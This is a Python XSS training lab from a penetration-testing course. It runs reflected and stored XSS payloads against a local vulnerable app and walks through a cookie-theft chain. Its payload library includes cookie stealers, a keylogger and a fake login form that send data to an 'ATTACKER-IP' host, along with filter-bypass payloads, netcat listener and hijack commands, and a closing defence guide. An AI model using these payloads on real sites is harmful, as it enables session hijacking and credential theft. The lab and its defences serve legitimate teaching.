#!/usr/bin/env python3
"""
============================================================================
MODULE 4, LAB 15: Cross-Site Scripting (XSS) — Full Attack Lab
============================================================================

🎯 OBJECTIVE: Understand XSS from the attacker's perspective. Learn how
              to discover, exploit, and escalate XSS vulnerabilities.

⚠️  LEGAL DISCLAIMER:
    This script is for EDUCATIONAL USE ONLY on the included vulnerable app.
    NEVER run these against systems you don't own or have permission to test.

============================================================================
📋 STUDENT SETUP — EVERYTHING YOU NEED (FRESH KALI INSTALL)
============================================================================

🖥️  ENVIRONMENT REQUIREMENTS:
    - Kali Linux (or any Debian-based Linux with Python 3)
    - A terminal and a web browser (Firefox recommended)
    - The vulnerable app from Module 3 (08_vulnerable_app.py)

📦 STEP-BY-STEP SETUP ON KALI:

    # 1. Update your system
    sudo apt update && sudo apt upgrade -y

    # 2. Ensure Python 3 and pip are installed (usually pre-installed on Kali)
    sudo apt install python3 python3-pip -y

    # 3. Install SQLite3 (usually pre-installed on Kali)
    sudo apt install sqlite3 -y

    # 4. Install Flask (the web framework the vulnerable app uses)
    pip3 install flask

    # 5. Install the requests library (for scripting HTTP attacks)
    pip3 install requests

    # 6. Install BeautifulSoup (for parsing HTML responses — optional)
    pip3 install beautifulsoup4

    # 7. Navigate to the lab folder
    cd "Module 3 — Vulnerable Application"

    # 8. Set up the vulnerable database
    python3 09_setup_vulnerable_db.py

    # 9. Start the vulnerable app (leave this terminal running!)
    python3 08_vulnerable_app.py

    # 10. Open a NEW terminal, navigate to Module 4
    cd "Module 4 — Attack Scripts"

    # 11. Run this XSS attack script
    python3 15_xss_attack.py

    # 12. Open Firefox and go to http://127.0.0.1:5000
    #     Login with:  admin / admin123
    #     Then visit /messages to see stored XSS payloads fire!

============================================================================
💡 WHAT IS XSS? — TEACH THIS FIRST
============================================================================

XSS (Cross-Site Scripting) is when an attacker injects malicious scripts
into web pages viewed by other users.

There are 3 TYPES of XSS:

┌─────────────────────────────────────────────────────────────────────┐
│ TYPE              │ HOW IT WORKS                                    │
├─────────────────────────────────────────────────────────────────────┤
│ 1. REFLECTED XSS  │ Payload is in the URL/request and "reflected"  │
│    (Non-Persistent)│ back in the response. Victim must click a      │
│                    │ crafted link.                                   │
│                    │ Example: /search?q=<script>alert(1)</script>   │
├─────────────────────────────────────────────────────────────────────┤
│ 2. STORED XSS     │ Payload is saved in the database and shown to  │
│    (Persistent)    │ EVERY user who views that page. Much more      │
│                    │ dangerous — no click needed after injection.    │
│                    │ Example: Forum post, message, profile bio      │
├─────────────────────────────────────────────────────────────────────┤
│ 3. DOM-BASED XSS  │ Payload manipulates the page's JavaScript      │
│                    │ (client-side) without going through the server.│
│                    │ Example: document.location.hash used unsafely  │
└─────────────────────────────────────────────────────────────────────┘

WHY XSS IS DANGEROUS:
    - Steal session cookies → Account takeover
    - Redirect users to phishing pages
    - Keylog everything the user types
    - Deface the website
    - Spread worms (Samy worm on MySpace, 2005)
    - Bypass CSRF protections
    - Read sensitive data visible on the page

============================================================================
"""

import requests
import sys
import time
import re
import json
from urllib.parse import quote, urlencode


# ============================================================================
# CONFIGURATION
# ============================================================================

BASE_URL = "http://127.0.0.1:5000"


# ============================================================================
# SECTION 1: XSS PAYLOAD LIBRARY
# ============================================================================
# 🔍 PENTEST NOTE:
#    A good pentester has a library of payloads categorized by:
#    - What they bypass (filters, WAFs, encoding)
#    - What context they work in (HTML, attribute, JavaScript, URL)
#    - What they achieve (alert, cookie steal, redirect)
#
# 💡 TEACHING POINT:
#    "Why so many payloads?" Because applications filter differently.
#    One payload might be blocked while another slips through.
# ============================================================================

XSS_PAYLOADS = {
    # ── CATEGORY 1: Basic Proof of Concept ──
    # These just pop an alert box to PROVE XSS exists.
    # In a pentest report, you show the alert box screenshot as proof.
    "basic": [
        {
            "name": "Classic script tag",
            "payload": "<script>alert('XSS')</script>",
            "explanation": """
                The simplest XSS payload. If the app renders this as HTML
                without escaping, the browser executes the JavaScript.
                The browser sees: <script>alert('XSS')</script>
                And runs: alert('XSS')
            """,
        },
        {
            "name": "Image tag with onerror",
            "payload": "<img src=x onerror=alert('XSS')>",
            "explanation": """
                The <img> tag tries to load 'x' as an image URL.
                'x' doesn't exist → the browser fires the 'onerror' event.
                onerror=alert('XSS') → JavaScript executes!
                
                WHY THIS IS USEFUL: Many filters block <script> tags
                but forget about event handlers like onerror, onload, etc.
            """,
        },
        {
            "name": "SVG tag with onload",
            "payload": "<svg onload=alert('XSS')>",
            "explanation": """
                <svg> is an HTML5 element for vector graphics.
                The 'onload' event fires as soon as the element loads.
                Many WAFs don't filter SVG tags.
            """,
        },
        {
            "name": "Body tag with onload",
            "payload": "<body onload=alert('XSS')>",
            "explanation": """
                If injected early in the page, a <body onload> will fire.
                This works if the injection point is before or replaces
                the existing body tag.
            """,
        },
    ],

    # ── CATEGORY 2: Filter Bypass Payloads ──
    # These are designed to get past common security filters.
    "filter_bypass": [
        {
            "name": "Case variation",
            "payload": "<ScRiPt>alert('XSS')</ScRiPt>",
            "explanation": """
                Some filters check for <script> in lowercase only.
                HTML tags are case-insensitive, so <ScRiPt> works fine.
                
                LESSON: Case-sensitive filtering is a WEAK defense.
            """,
        },
        {
            "name": "Double encoding",
            "payload": "<img src=x onerror=&#x61;&#x6C;&#x65;&#x72;&#x74;&#x28;&#x31;&#x29;>",
            "explanation": """
                The onerror value uses HTML entity encoding.
                &#x61; = 'a', &#x6C; = 'l', &#x65; = 'e', etc.
                The browser decodes HTML entities BEFORE executing JS.
                So &#x61;&#x6C;&#x65;&#x72;&#x74;&#x28;&#x31;&#x29; = alert(1)
                
                LESSON: Encoding tricks bypass string-matching filters.
            """,
        },
        {
            "name": "Tag broken across lines",
            "payload": "<img\nsrc=x\nonerror=alert('XSS')>",
            "explanation": """
                Newline characters (\\n) break up the tag.
                Some regex filters look for <img src=... onerror=...>
                on a single line. Newlines defeat line-based regex.
                The browser still parses it correctly.
            """,
        },
        {
            "name": "JavaScript protocol in href",
            "payload": "<a href=\"javascript:alert('XSS')\">Click Me</a>",
            "explanation": """
                The javascript: protocol in an href attribute.
                When the user clicks the link, JS executes.
                This bypasses filters looking only for <script> tags.
                
                REAL WORLD: This is common in user profile links,
                forum signatures, and comment sections.
            """,
        },
        {
            "name": "Event handler without quotes",
            "payload": "<img src=x onerror=alert(String.fromCharCode(88,83,83))>",
            "explanation": """
                String.fromCharCode(88,83,83) = 'XSS'
                No quote characters needed at all!
                Bypasses filters that strip or escape quotes.
            """,
        },
        {
            "name": "Nested/broken tags",
            "payload": "<<script>alert('XSS')//<</script>",
            "explanation": """
                Extra < characters confuse simple tag-stripping filters.
                The filter may remove one layer but leave the payload intact.
                This is called 'recursive tag injection'.
            """,
        },
    ],

    # ── CATEGORY 3: Cookie Stealing Payloads ──
    # In a REAL attack, these send the victim's cookies to an attacker server.
    # Here we simulate it with document.title or by writing to the page.
    "cookie_theft": [
        {
            "name": "Cookie stealer (exfiltrate via image)",
            "payload": "<script>new Image().src='http://ATTACKER-IP:8888/steal?c='+document.cookie;</script>",
            "explanation": """
                HOW THIS WORKS (STEP BY STEP):
                1. The browser executes this JavaScript
                2. It creates a new <img> element 
                3. The 'src' is set to the attacker's server + the victim's cookie
                4. The browser makes a GET request to load the "image"
                5. The attacker's server receives the cookie in the URL!
                
                The victim sees NOTHING — no popup, no redirect.
                The attacker now has the session cookie and can impersonate the victim.
                
                TO SIMULATE: Start a listener with:
                    python3 -m http.server 8888
                Then replace ATTACKER-IP with your Kali machine IP.
            """,
        },
        {
            "name": "Cookie stealer (exfiltrate via fetch)",
            "payload": "<script>fetch('http://ATTACKER-IP:8888/steal?c='+document.cookie)</script>",
            "explanation": """
                Same concept but uses the modern fetch() API instead of Image().
                fetch() is less likely to be blocked by Content Security Policy
                in some configurations.
            """,
        },
        {
            "name": "Display cookies on page (proof of concept)",
            "payload": "<script>document.write('<h1 style=color:red>COOKIES: '+document.cookie+'</h1>')</script>",
            "explanation": """
                This is a SAFE demo payload — it just displays the cookies
                on the page instead of sending them to an attacker.
                
                Use this in your lab to PROVE cookie access without
                needing an external server.
            """,
        },
    ],

    # ── CATEGORY 4: Session Hijacking / Advanced ──
    "advanced": [
        {
            "name": "Keylogger injection",
            "payload": "<script>document.onkeypress=function(e){new Image().src='http://ATTACKER-IP:8888/log?k='+e.key;}</script>",
            "explanation": """
                This installs a keylogger on the page!
                Every key the victim presses is sent to the attacker's server.
                
                HOW: 'onkeypress' event fires for every keystroke.
                Each keystroke triggers an image load to the attacker's server.
                
                IMPACT: If injected on a login page, captures username & password.
                This is why Stored XSS is rated HIGH severity.
            """,
        },
        {
            "name": "Page redirect to phishing site",
            "payload": "<script>window.location='http://ATTACKER-IP:8888/phish.html'</script>",
            "explanation": """
                Redirects the victim to a fake login page that looks identical
                to the real one. The victim enters credentials, which go to
                the attacker.
                
                This is called a 'Phishing via XSS' attack.
                Very effective because the URL started on the LEGITIMATE domain.
            """,
        },
        {
            "name": "HTML injection — fake login form",
            "payload": '<div style="position:fixed;top:0;left:0;width:100%;height:100%;background:#0a0a1a;z-index:9999;display:flex;align-items:center;justify-content:center;"><div style="background:#1a1a2e;padding:40px;border-radius:8px;border:1px solid #6c3fa0;"><h2 style="color:#a78bfa;">Session Expired — Please Re-Login</h2><form action="http://ATTACKER-IP:8888/steal"><input name="user" placeholder="Username" style="display:block;margin:10px 0;padding:10px;width:300px;"><input name="pass" type="password" placeholder="Password" style="display:block;margin:10px 0;padding:10px;width:300px;"><button type="submit" style="background:#6c3fa0;color:white;padding:10px 20px;border:none;border-radius:4px;cursor:pointer;">Login</button></form></div></div>',
            "explanation": """
                This is NOT JavaScript — it's pure HTML injection!
                It overlays a FAKE login form on top of the real page.
                
                The form submits credentials to the attacker's server.
                The victim thinks their session expired and re-enters credentials.
                
                KEY INSIGHT: XSS isn't just about <script> tags.
                HTML injection alone can be devastating.
            """,
        },
        {
            "name": "DOM manipulation — deface page",
            "payload": "<script>document.body.innerHTML='<h1 style=\"color:red;text-align:center;margin-top:200px;\">HACKED BY STUDENT LAB</h1>';</script>",
            "explanation": """
                Replaces the ENTIRE page content with a defacement message.
                In real attacks, defacement is used for:
                - Hacktivism (political messages)
                - Demonstrating compromise in a pentest
                - Distraction while other attacks happen in background
            """,
        },
    ],
}


# ============================================================================
# SECTION 2: ATTACK FUNCTIONS
# ============================================================================

class XSSAttacker:
    """
    Automated XSS attack toolkit targeting the vulnerable app.
    
    🔍 TEACHING POINT:
       This class shows students how to:
       1. Authenticate to a web app with Python
       2. Inject payloads via different input vectors
       3. Verify if the payload was stored/reflected
       4. Understand why different payloads work
    """

    def __init__(self, base_url):
        self.base_url = base_url
        self.session = requests.Session()
        # Track results
        self.results = {
            "reflected_xss": [],
            "stored_xss": [],
            "total_tested": 0,
            "total_successful": 0,
        }

    # ── Step 1: Login to the app ──

    def login(self, username="admin", password="admin123"):
        """
        Authenticate to the web app.
        
        🔍 WHY: Many XSS vulnerabilities are behind authentication.
        You need to be logged in to reach the vulnerable endpoints.
        """
        print(f"\n  [*] Logging in as '{username}'...")
        try:
            resp = self.session.post(
                f"{self.base_url}/login",
                data={"username": username, "password": password},
                allow_redirects=True
            )
            if "Welcome" in resp.text or "Dashboard" in resp.text:
                print(f"  [+] ✅ Login successful!")
                return True
            else:
                print(f"  [-] ❌ Login failed!")
                return False
        except requests.exceptions.ConnectionError:
            print(f"  [!] ❌ Cannot connect to {self.base_url}")
            print(f"  [!] Make sure the vulnerable app is running:")
            print(f"  [!]   cd 'Module 3 — Vulnerable Application'")
            print(f"  [!]   python3 09_setup_vulnerable_db.py")
            print(f"  [!]   python3 08_vulnerable_app.py")
            return False

    # ── Step 2: Test Reflected XSS ──

    def test_reflected_xss(self):
        """
        Test for REFLECTED XSS on the search endpoint.
        
        ┌─────────────────────────────────────────────────────────────┐
        │ REFLECTED XSS FLOW:                                        │
        │                                                             │
        │ Attacker crafts URL:                                        │
        │   http://target.com/search?q=<script>alert(1)</script>     │
        │                          ↓                                  │
        │ Sends link to victim (email, chat, social media)           │
        │                          ↓                                  │
        │ Victim clicks the link                                      │
        │                          ↓                                  │
        │ Server includes the payload in the HTML response           │
        │                          ↓                                  │
        │ Victim's browser executes the JavaScript                    │
        │                          ↓                                  │
        │ Attacker steals cookie / session / data                    │
        └─────────────────────────────────────────────────────────────┘
        
        🔍 HOW WE DETECT IT:
           We send a payload, then check if it appears UNESCAPED in the
           response HTML. If our exact <script> tag appears in the response,
           it would execute in a browser.
        """
        print(f"\n{'═' * 60}")
        print(f"  🔍 PHASE 1: Testing REFLECTED XSS on /search")
        print(f"{'═' * 60}")
        print(f"  Target: {self.base_url}/search?q=<PAYLOAD>")
        print(f"  Method: GET parameter injection")
        print()

        test_payloads = [
            # (payload, description)
            ("<script>alert('REFLECTED-XSS')</script>",
             "Classic <script> tag — will it render unescaped?"),
            ("<img src=x onerror=alert(1)>",
             "Image tag with onerror — bypasses <script> filters"),
            ("<svg onload=alert(1)>",
             "SVG with onload — less commonly filtered"),
            ("</td><script>alert(1)</script><td>",
             "Breaking out of HTML table cell context"),
            ("'-alert(1)-'",
             "Attempting to break out of JavaScript string context"),
            ("<details open ontoggle=alert(1)>",
             "HTML5 details element — newer, often unfiltered"),
            ("<marquee onstart=alert(1)>",
             "Legacy HTML element — some filters miss this"),
        ]

        for payload, description in test_payloads:
            self.results["total_tested"] += 1
            
            print(f"  [*] Testing: {description}")
            print(f"      Payload: {payload}")

            try:
                resp = self.session.get(
                    f"{self.base_url}/search",
                    params={"q": payload}
                )

                # Check if the payload appears UNESCAPED in the response
                # If the app properly escapes, < becomes &lt; and > becomes &gt;
                if payload in resp.text:
                    print(f"      ✅ VULNERABLE! Payload reflected without encoding!")
                    print(f"      → In a browser, this would EXECUTE as JavaScript")
                    self.results["reflected_xss"].append(payload)
                    self.results["total_successful"] += 1
                elif payload.replace("<", "&lt;").replace(">", "&gt;") in resp.text:
                    print(f"      🛡️ SAFE — Payload was HTML-encoded (escaped)")
                else:
                    print(f"      ⚠️  Payload was modified or stripped — partial protection")
                
                print()

            except Exception as e:
                print(f"      [!] Error: {e}")
                print()

    # ── Step 3: Test Stored XSS ──

    def test_stored_xss(self):
        """
        Test for STORED XSS via the messages feature.
        
        ┌─────────────────────────────────────────────────────────────┐
        │ STORED XSS FLOW (MORE DANGEROUS):                          │
        │                                                             │
        │ Attacker sends a message containing malicious JavaScript    │
        │                          ↓                                  │
        │ The app stores the message in the DATABASE                  │
        │                          ↓                                  │
        │ When ANY user views their messages...                       │
        │                          ↓                                  │
        │ The server loads the malicious message from the DB          │
        │                          ↓                                  │
        │ The server includes it in the HTML WITHOUT escaping         │
        │                          ↓                                  │
        │ The victim's browser executes the JavaScript automatically! │
        │                          ↓                                  │
        │ NO CLICK NEEDED — just viewing the page is enough           │
        └─────────────────────────────────────────────────────────────┘
        
        🔍 WHY STORED XSS IS WORSE THAN REFLECTED:
           - Affects ALL users who view the page, not just one
           - Persists in the database — keeps firing until removed
           - No need to trick the user into clicking a link
           - Can spread like a worm (the Samy MySpace worm infected
             1 million profiles in 20 hours!)
        """
        print(f"\n{'═' * 60}")
        print(f"  💉 PHASE 2: Testing STORED XSS via /messages")
        print(f"{'═' * 60}")
        print(f"  Target: {self.base_url}/messages")
        print(f"  Method: POST — inject via message body")
        print(f"  Victim: User ID 1 (admin) — messages will appear in admin's inbox")
        print()

        # Stored XSS payloads — these get saved to the database
        stored_payloads = [
            {
                "subject": "Hello from IT Support",
                "body": "<script>alert('STORED-XSS: Your cookies would be stolen here!')</script>",
                "explanation": "Classic stored script injection via message body",
            },
            {
                "subject": "Check out this image",
                "body": '<img src="x" onerror="alert(\'Stored XSS via img tag!\')">',
                "explanation": "Image tag payload — fires when the email is viewed",
            },
            {
                "subject": "Important Security Update",
                "body": '<div style="background:red;color:white;padding:20px;font-size:24px;text-align:center;">⚠️ YOUR ACCOUNT HAS BEEN COMPROMISED ⚠️<br><br><a href="http://127.0.0.1:8888/phish" style="color:white;">Click here to secure your account</a></div>',
                "explanation": "HTML injection — fake security warning with phishing link",
            },
            {
                "subject": "Meeting Notes",
                "body": "<script>document.write('<h2 style=color:red>Cookie: '+document.cookie+'</h2>')</script>",
                "explanation": "Cookie display — proves we can access document.cookie",
            },
            {
                "subject": "Quick Question",
                "body": '<svg onload="alert(\'SVG Stored XSS\')">',
                "explanation": "SVG payload — often bypasses input filters",
            },
        ]

        for i, item in enumerate(stored_payloads, 1):
            self.results["total_tested"] += 1
            
            print(f"  [{i}/{len(stored_payloads)}] Injecting: {item['explanation']}")
            print(f"      Subject: {item['subject']}")
            print(f"      Payload: {item['body'][:80]}{'...' if len(item['body']) > 80 else ''}")

            try:
                resp = self.session.post(
                    f"{self.base_url}/messages",
                    data={
                        "recipient_id": "1",       # Send to admin (user ID 1)
                        "subject": item["subject"],
                        "body": item["body"],
                    },
                    allow_redirects=True
                )

                # Verify the payload was stored — check if it appears in the response
                if item["body"] in resp.text or "safe" in resp.text.lower():
                    print(f"      ✅ STORED! Payload is now in the database")
                    print(f"      → When admin views messages, this payload EXECUTES")
                    self.results["stored_xss"].append(item["body"])
                    self.results["total_successful"] += 1
                else:
                    print(f"      ⚠️  Payload may have been filtered or sanitized")
                
                print()

            except Exception as e:
                print(f"      [!] Error: {e}")
                print()

        # Verify stored payloads by reading the messages page
        print(f"\n  [*] Verifying stored payloads by loading /messages...")
        try:
            resp = self.session.get(f"{self.base_url}/messages")
            
            found_count = 0
            for item in stored_payloads:
                if item["body"] in resp.text:
                    found_count += 1

            print(f"  [+] {found_count}/{len(stored_payloads)} payloads confirmed stored in page HTML")
            
            if found_count > 0:
                print(f"\n  ⚠️  CRITICAL FINDING:")
                print(f"      The message body is rendered with Jinja2's '| safe' filter.")
                print(f"      This means ALL HTML and JavaScript is executed as-is.")
                print(f"      An attacker can steal sessions from every user who")
                print(f"      views their messages.")
        except Exception as e:
            print(f"  [!] Error verifying: {e}")

    # ── Step 4: Demonstrate Cookie Theft Attack Chain ──

    def demo_cookie_theft_chain(self):
        """
        Walk through a COMPLETE cookie theft attack chain.
        
        🔍 TEACHING POINT:
           This is how a real attacker compromises accounts via XSS.
           We simulate each step so students understand the full chain.
        """
        print(f"\n{'═' * 60}")
        print(f"  🍪 PHASE 3: Cookie Theft Attack Chain (Simulation)")
        print(f"{'═' * 60}")
        print()
        
        print("  ┌──────────────────────────────────────────────────────────┐")
        print("  │  ATTACK CHAIN: XSS → Cookie Theft → Session Hijacking   │")
        print("  └──────────────────────────────────────────────────────────┘")
        print()
        
        # Step 1
        print("  📌 STEP 1: Attacker discovers XSS on /messages (Stored XSS)")
        print("     • The attacker tested payloads and found the message body")
        print("       is rendered without sanitization.")
        print()
        
        # Step 2
        print("  📌 STEP 2: Attacker crafts a cookie-stealing payload")
        print("     Payload:")
        print('     <script>')
        print("       // Create an invisible image element")
        print("       var img = new Image();")
        print("       // Set the src to the attacker's server, appending the cookie")
        print("       img.src = 'http://ATTACKER-IP:8888/steal?cookie=' + document.cookie;")
        print('     </script>')
        print()
        print("     💡 EXPLANATION:")
        print("        - new Image() creates an <img> element in memory")
        print("        - Setting .src makes the browser issue a GET request")
        print("        - document.cookie contains the session token")
        print("        - The attacker's server receives the cookie in the URL")
        print("        - The victim sees NOTHING — no popup, no redirect")
        print()
        
        # Step 3
        print("  📌 STEP 3: Attacker starts a listener to catch stolen cookies")
        print("     On Kali, run:")
        print("       python3 -m http.server 8888")
        print()
        print("     Or for a cleaner capture, use netcat:")
        print("       nc -lvnp 8888")
        print()
        
        # Step 4
        print("  📌 STEP 4: Attacker sends the payload as a message to the victim")
        
        theft_payload = (
            '<script>new Image().src="http://127.0.0.1:8888/steal?cookie="+document.cookie;</script>'
        )
        
        print(f"     Sending message to admin (user ID 1)...")
        try:
            resp = self.session.post(
                f"{self.base_url}/messages",
                data={
                    "recipient_id": "1",
                    "subject": "Urgent: Password Reset Required",
                    "body": theft_payload,
                },
                allow_redirects=True
            )
            if resp.status_code == 200:
                print(f"     ✅ Payload delivered!")
            else:
                print(f"     ⚠️  Response: {resp.status_code}")
        except Exception as e:
            print(f"     [!] Error: {e}")
        print()
        
        # Step 5
        print("  📌 STEP 5: Victim (admin) views their messages")
        print("     • Admin navigates to /messages")
        print("     • The page loads, including the stored payload from the DB")
        print("     • The browser executes: new Image().src='http://...' + cookie")
        print("     • A request is sent to the attacker's server with the cookie")
        print()
        
        # Step 6
        print("  📌 STEP 6: Attacker receives the cookie on their listener")
        print('     Attacker sees in terminal:')
        print('       GET /steal?cookie=session=eyJhb...xyz HTTP/1.1')
        print()
        
        # Step 7
        print("  📌 STEP 7: Attacker uses the stolen cookie to hijack the session")
        print("     In Firefox → F12 → Console:")
        print("       document.cookie = 'session=eyJhb...xyz';")
        print("     Then refresh — attacker is now logged in as admin!")
        print()
        print("     Or with curl:")
        print("       curl -b 'session=eyJab...xyz' http://127.0.0.1:5000/admin")
        print()
        
        # Show current session cookies as proof
        print("  📌 PROOF — Current session cookies from our requests.Session():")
        for cookie in self.session.cookies:
            print(f"     🍪 {cookie.name} = {cookie.value[:50]}...")
        print()
        print("     ☝️  This is what the attacker would steal!")

    # ── Step 5: Test XSS in different contexts ──

    def test_context_injection(self):
        """
        Test XSS in different HTML contexts.
        
        🔍 TEACHING POINT:
           Where your payload lands matters! The same payload doesn't
           work in every context. A pentester must understand HTML parsing.
           
        ┌─────────────────────────────────────────────────────────────┐
        │ CONTEXT          │ EXAMPLE                                  │
        ├─────────────────────────────────────────────────────────────┤
        │ HTML body         │ <p>USER_INPUT</p>                       │
        │ HTML attribute    │ <input value="USER_INPUT">              │
        │ JavaScript string │ var x = "USER_INPUT";                   │
        │ URL parameter     │ <a href="/page?q=USER_INPUT">           │
        │ CSS value         │ style="color: USER_INPUT"               │
        └─────────────────────────────────────────────────────────────┘
        """
        print(f"\n{'═' * 60}")
        print(f"  🎯 PHASE 4: Context-Based XSS Testing")
        print(f"{'═' * 60}")
        print()
        
        print("  Testing different injection contexts on the search endpoint...")
        print()
        
        context_tests = [
            {
                "context": "HTML Body",
                "payload": "<h1>XSS</h1>",
                "check": "<h1>XSS</h1>",
                "explanation": "If the app renders our <h1> tag, it processes HTML.\n"
                               "      If we can inject HTML, we can inject <script> tags too.",
            },
            {
                "context": "Breaking out of an attribute",
                "payload": '"><script>alert(1)</script><input value="',
                "check": "<script>alert(1)</script>",
                "explanation": 'If input lands in value="USER_INPUT", we close the attribute\n'
                               '      with "> and inject our <script> tag.',
            },
            {
                "context": "Event handler injection",
                "payload": '" onfocus=alert(1) autofocus="',
                "check": "onfocus=alert",
                "explanation": "If input lands inside an attribute, we can inject NEW attributes.\n"
                               "      onfocus fires when the element gets focus, autofocus triggers it.",
            },
        ]
        
        for test in context_tests:
            print(f"  Context: {test['context']}")
            print(f"  Payload: {test['payload']}")
            print(f"  Logic:   {test['explanation']}")
            
            try:
                resp = self.session.get(
                    f"{self.base_url}/search",
                    params={"q": test["payload"]}
                )
                
                if test["check"] in resp.text:
                    print(f"  Result:  ✅ REFLECTED — browser would process this!")
                else:
                    print(f"  Result:  🛡️ Encoded or filtered")
            except Exception as e:
                print(f"  Result:  [!] Error: {e}")
            print()

    # ── Results summary ──

    def print_results(self):
        """Print a summary of all XSS findings."""
        print(f"\n{'═' * 60}")
        print(f"  📊 XSS ATTACK RESULTS SUMMARY")
        print(f"{'═' * 60}")
        print(f"  Total payloads tested:     {self.results['total_tested']}")
        print(f"  Successful injections:     {self.results['total_successful']}")
        print(f"  Reflected XSS found:       {len(self.results['reflected_xss'])}")
        print(f"  Stored XSS found:          {len(self.results['stored_xss'])}")
        print()
        
        if self.results["reflected_xss"]:
            print(f"  Reflected XSS payloads that worked:")
            for p in self.results["reflected_xss"]:
                print(f"    → {p[:70]}{'...' if len(p) > 70 else ''}")
        
        if self.results["stored_xss"]:
            print(f"\n  Stored XSS payloads that worked:")
            for p in self.results["stored_xss"]:
                print(f"    → {p[:70]}{'...' if len(p) > 70 else ''}")
        
        # CVSS-style severity rating
        severity = "LOW"
        if self.results["stored_xss"]:
            severity = "CRITICAL"
        elif self.results["reflected_xss"]:
            severity = "HIGH"
        
        print(f"\n  ┌──────────────────────────────────────────────┐")
        print(f"  │  Overall XSS Severity: {severity:<22}  │")
        print(f"  │  CVSS Score (Stored XSS): 8.1 (High)        │")
        print(f"  │  OWASP Category: A03:2021 Injection          │")
        print(f"  └──────────────────────────────────────────────┘")


# ============================================================================
# SECTION 3: XSS PREVENTION REFERENCE
# ============================================================================

def print_prevention_guide():
    """
    Print a comprehensive guide on preventing XSS.
    
    🔍 TEACHING POINT:
       A pentester doesn't just find bugs — they RECOMMEND FIXES.
       Your pentest report must include remediation steps.
    """
    print(f"\n{'═' * 60}")
    print(f"  🛡️ XSS PREVENTION GUIDE — For Your Pentest Reports")
    print(f"{'═' * 60}")
    
    print("""
  ┌──────────────────────────────────────────────────────────────────┐
  │ DEFENSE #1: OUTPUT ENCODING (Most Important!)                    │
  ├──────────────────────────────────────────────────────────────────┤
  │                                                                  │
  │ VULNERABLE (Jinja2):                                             │
  │   {{ user_input | safe }}     ← NEVER use | safe on user input  │
  │                                                                  │
  │ SECURE (Jinja2):                                                 │
  │   {{ user_input }}            ← Auto-escapes < > " & '          │
  │   {{ user_input | e }}        ← Explicit escaping                │
  │                                                                  │
  │ Python:                                                          │
  │   import html                                                    │
  │   safe = html.escape(user_input)                                 │
  │   # <script> becomes &lt;script&gt;                              │
  │   # The browser displays it as TEXT, not code                    │
  └──────────────────────────────────────────────────────────────────┘

  ┌──────────────────────────────────────────────────────────────────┐
  │ DEFENSE #2: CONTENT SECURITY POLICY (CSP)                        │
  ├──────────────────────────────────────────────────────────────────┤
  │                                                                  │
  │ HTTP Header:                                                     │
  │   Content-Security-Policy: default-src 'self';                   │
  │                            script-src 'self';                    │
  │                            style-src 'self' 'unsafe-inline';     │
  │                            img-src 'self' data:;                 │
  │                                                                  │
  │ This tells the browser:                                          │
  │   - Only run scripts from OUR domain (not inline/injected)       │
  │   - Only load images from our domain                             │
  │   - Only load styles from our domain                             │
  │                                                                  │
  │ Even if XSS payload is injected, the browser REFUSES to run it!  │
  └──────────────────────────────────────────────────────────────────┘

  ┌──────────────────────────────────────────────────────────────────┐
  │ DEFENSE #3: INPUT VALIDATION                                     │
  ├──────────────────────────────────────────────────────────────────┤
  │                                                                  │
  │ import re                                                        │
  │                                                                  │
  │ # Whitelist approach — only allow expected characters            │
  │ def validate_username(name):                                     │
  │     return bool(re.match(r'^[a-zA-Z0-9_]{3,30}$', name))       │
  │                                                                  │
  │ # Reject known-bad patterns                                      │
  │ DANGEROUS_PATTERNS = ['<script', 'javascript:', 'onerror',       │
  │                       'onload', 'onclick', 'eval(', 'document.'] │
  │                                                                  │
  │ def is_safe(text):                                               │
  │     for pattern in DANGEROUS_PATTERNS:                           │
  │         if pattern.lower() in text.lower():                      │
  │             return False                                         │
  │     return True                                                  │
  │                                                                  │
  │ ⚠️  INPUT VALIDATION ALONE IS NOT ENOUGH.                       │
  │    Always combine with output encoding!                          │
  └──────────────────────────────────────────────────────────────────┘

  ┌──────────────────────────────────────────────────────────────────┐
  │ DEFENSE #4: HttpOnly & Secure Cookie Flags                       │
  ├──────────────────────────────────────────────────────────────────┤
  │                                                                  │
  │ Flask:                                                           │
  │   app.config['SESSION_COOKIE_HTTPONLY'] = True                   │
  │   app.config['SESSION_COOKIE_SECURE'] = True                    │
  │   app.config['SESSION_COOKIE_SAMESITE'] = 'Lax'                │
  │                                                                  │
  │ HttpOnly = JavaScript CANNOT access document.cookie              │
  │ Secure   = Cookie only sent over HTTPS                           │
  │ SameSite = Cookie not sent in cross-site requests                │
  │                                                                  │
  │ Even if XSS exists, cookie theft becomes IMPOSSIBLE!             │
  └──────────────────────────────────────────────────────────────────┘

  ┌──────────────────────────────────────────────────────────────────┐
  │ DEFENSE #5: Sanitization Libraries                               │
  ├──────────────────────────────────────────────────────────────────┤
  │                                                                  │
  │ If you MUST allow some HTML (e.g., rich text editor):            │
  │                                                                  │
  │   pip3 install bleach                                            │
  │   import bleach                                                  │
  │   clean = bleach.clean(user_input,                               │
  │       tags=['b', 'i', 'u', 'a', 'p'],                          │
  │       attributes={'a': ['href']},                                │
  │       strip=True                                                 │
  │   )                                                              │
  │   # Allows <b>, <i>, <u>, <a>, <p> — strips EVERYTHING else    │
  │   # <script> tags → removed entirely                             │
  └──────────────────────────────────────────────────────────────────┘
    """)


# ============================================================================
# SECTION 4: INTERACTIVE PAYLOAD EXPLORER
# ============================================================================

def explore_payloads():
    """Let students explore the payload library interactively."""
    print(f"\n{'═' * 60}")
    print(f"  📚 XSS PAYLOAD LIBRARY — Learn Each Payload")
    print(f"{'═' * 60}")
    
    for category, payloads in XSS_PAYLOADS.items():
        print(f"\n  ── Category: {category.upper().replace('_', ' ')} ──")
        print(f"  {'─' * 50}")
        
        for i, p in enumerate(payloads, 1):
            print(f"\n  [{i}] {p['name']}")
            print(f"      Payload:     {p['payload'][:75]}{'...' if len(p['payload']) > 75 else ''}")
            # Clean up explanation whitespace
            explanation = p['explanation'].strip()
            for line in explanation.split('\n'):
                print(f"      {line.strip()}")


# ============================================================================
# MAIN — Run the full XSS attack lab
# ============================================================================

def main():
    print("=" * 70)
    print("  ⚡ XSS (Cross-Site Scripting) Attack Lab")
    print("  Module 4: Attack Scripts")
    print("=" * 70)
    print()
    print("  This script demonstrates XSS attacks against the vulnerable app.")
    print("  Make sure 08_vulnerable_app.py is running on port 5000!")
    print()
    
    # ── Phase 0: Payload education ──
    explore_payloads()
    
    # ── Create attacker instance ──
    attacker = XSSAttacker(BASE_URL)
    
    # ── Phase 1: Login ──
    if not attacker.login():
        print("\n  [!] Cannot proceed without authentication.")
